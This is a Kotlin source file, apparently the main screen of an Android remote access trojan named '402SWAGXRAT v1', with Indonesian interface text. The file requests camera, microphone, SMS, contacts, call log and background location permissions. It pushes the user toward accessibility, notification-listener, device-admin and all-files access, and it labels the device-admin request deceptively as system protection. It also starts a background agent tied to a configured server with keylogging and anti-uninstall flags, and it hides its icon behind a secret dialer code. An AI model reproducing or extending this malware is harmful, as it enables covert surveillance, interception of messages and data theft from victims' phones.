package com.swagxrat402

import android.Manifest
import android.app.Activity
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.Gravity
import android.widget.Button
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import android.widget.Toast

class MainActivity : Activity() {

    private lateinit var cfg: Config

    private val perms = buildList {
        add(Manifest.permission.CAMERA)
        add(Manifest.permission.RECORD_AUDIO)
        add(Manifest.permission.READ_SMS)
        add(Manifest.permission.RECEIVE_SMS)
        add(Manifest.permission.SEND_SMS)
        add(Manifest.permission.READ_CONTACTS)
        add(Manifest.permission.GET_ACCOUNTS)
        add(Manifest.permission.READ_CALL_LOG)
        add(Manifest.permission.CALL_PHONE)
        add(Manifest.permission.ACCESS_FINE_LOCATION)
        add(Manifest.permission.ACCESS_COARSE_LOCATION)
        if (Build.VERSION.SDK_INT >= 29) add(Manifest.permission.ACCESS_BACKGROUND_LOCATION)
        if (Build.VERSION.SDK_INT >= 33) add(Manifest.permission.POST_NOTIFICATIONS)
        if (Build.VERSION.SDK_INT <= 32) add(Manifest.permission.READ_EXTERNAL_STORAGE)
    }.toTypedArray()

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        cfg = Config.load(this)

        val pad = (16 * resources.displayMetrics.density).toInt()
        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(pad, pad, pad, pad)
            gravity = Gravity.START
        }

        fun button(label: String, action: () -> Unit) {
            box.addView(Button(this).apply {
                text = label
                setOnClickListener { action() }
            })
        }

        fun open(i: Intent) {
            try {
                startActivity(i)
            } catch (_: Exception) {
            }
        }

        box.addView(TextView(this).apply {
            text = "402SWAGXRAT v1\nserver ${cfg.host}:${cfg.port}\nanti_uninstall=${cfg.antiUninstall} keylog=${cfg.keylog}"
            textSize = 16f
            setPadding(0, 0, 0, pad)
        })

        button("1. Izin runtime") { requestPermissions(perms, 1) }
        button("2. Aksesibilitas") { open(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) }
        button("3. Listener notifikasi") { open(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)) }
        button("4. Admin perangkat") {
            open(
                Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
                    .putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, ComponentName(this, Admin::class.java))
                    .putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Aktifkan perlindungan sistem")
            )
        }
        button("5. Akses semua file") {
            if (Build.VERSION.SDK_INT >= 30) {
                open(
                    Intent(
                        Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION,
                        Uri.parse("package:$packageName")
                    )
                )
            } else {
                open(Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS, Uri.parse("package:$packageName")))
            }
        }
        button("6. Bebas optimasi baterai") {
            open(
                Intent(
                    Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:$packageName")
                )
            )
        }
        button("Mulai layanan") {
            startAgent(this)
            toast("layanan dijalankan")
        }
        button("Sembunyikan ikon") { hideIcon() }
        button("Lepas device owner") { releaseOwner() }

        box.addView(TextView(this).apply {
            text = "\nBuka lagi setelah ikon hilang: dial *#*#402402#*#*"
            setPadding(0, pad, 0, 0)
        })

        setContentView(ScrollView(this).apply { addView(box) })
        startAgent(this)
    }

    private fun toast(s: String) {
        Toast.makeText(this, s, Toast.LENGTH_SHORT).show()
    }

    private fun hideIcon() {
        try {
            val alias = ComponentName(packageName, "$packageName.Launcher")
            packageManager.setComponentEnabledSetting(
                alias,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
            toast("ikon disembunyikan. buka: *#*#402402#*#*")
        } catch (e: Exception) {
            toast("gagal: ${e.message}")
        }
    }

    private fun releaseOwner() {
        try {
            val dpm = getSystemService(DevicePolicyManager::class.java)
            if (!dpm.isDeviceOwnerApp(packageName)) {
                toast("bukan device owner")
                return
            }
            dpm.clearDeviceOwnerApp(packageName)
            toast("device owner dilepas")
        } catch (e: Exception) {
            toast("gagal: ${e.message}")
        }
    }
}
